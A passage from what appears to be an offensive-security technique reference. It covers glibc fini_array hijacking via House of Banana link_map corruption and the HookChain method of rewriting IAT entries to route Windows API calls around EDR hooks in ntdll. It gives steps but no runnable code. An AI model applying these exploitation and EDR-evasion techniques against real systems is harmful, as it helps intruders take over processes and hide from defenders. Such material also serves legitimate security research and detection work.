as `((fini_t) array[sz]) ()` with no arguments (same call text on 2.37-2.42). On x86-64 the compiled loop loads only the
target and writes `rbx`/`rax` per iteration, so `rdi`, `rsi`, `rdx`, `rcx` are whatever the previous function left and each
function's side effects set up the next.

Drive a chain by corrupting `link_map->l_addr` or `l_info[DT_FINI_ARRAY]` so the array lives in attacker memory (House of
Banana, `offensive-coding/heap-exploitation-dev/references/house-family-atlas.md`), fill it with landing-pad function
addresses and lay out the data the functions read. One pass per map: the loop runs only `if (l->l_init_called)` and the
flag is cleared on entry. The call text is present on glibc 2.37–2.42; disassemble the target build on each
architecture before relying on preserved registers; forward gadget identification is in
`offensive-coding/rop-development-dev/references/tooling-and-workflow.md`.

---

## 13. HookChain — IAT Rewriting + Indirect Syscall (2024)

### Concept

Instead of patching ntdll or remapping it, HookChain overwrites the process's own IAT so
that all calls to `kernel32.dll`, `kernelbase.dll`, etc. route through clean ntdll addresses.

### How It Works

```
1. Map a fresh copy of ntdll from \\KnownDlls\\ntdll.dll or disk
2. For each hooked NT function: resolve SSN via Halo's Gate on the fresh copy
3. Build a trampoline stub per function: MOV R10,RCX; MOV EAX,SSN; JMP [gadget]
4. Overwrite the process's IAT entries for kernel32/kernelbase/user32
   -> point them to the trampoline stubs
5. All subsequent API calls from the application bypass ntdll hooks transparently
```

### Key Properties

- **No source code changes needed** for the target application
- All Win32 subsystem calls (kernel32, kernelbase, user32) are transparently redirected
- EDR hooks in ntdll are never reached — calls go directly to clean trampoline → syscall
- Combines IAT hooking + SSN resolution + indirect syscall in one unified approach
- Works against EDRs that only hook ntdll (does NOT bypass kernel callbacks)
